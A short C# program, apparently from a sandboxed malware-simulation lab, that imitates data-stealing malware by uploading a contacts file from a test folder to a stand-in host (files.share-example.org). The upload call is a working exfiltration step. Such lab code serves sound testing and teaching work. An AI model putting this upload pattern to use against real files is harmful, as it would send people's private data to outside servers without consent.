// Sends one file of the test folder to a server, as data-stealing malware does. In the sandbox the
// fake internet receives it; nothing leaves the PC.
using System;
using System.Net;
static class Program
{
    static void Main()
    {
        Lab.Check();
        string file = System.IO.Path.Combine(Lab.Folder, @"Documents\Contacts.csv");
        using (var web = new WebClient()) web.UploadFile("http://files.share-example.org/upload", file);
        Console.WriteLine("Sent " + file);
    }
}
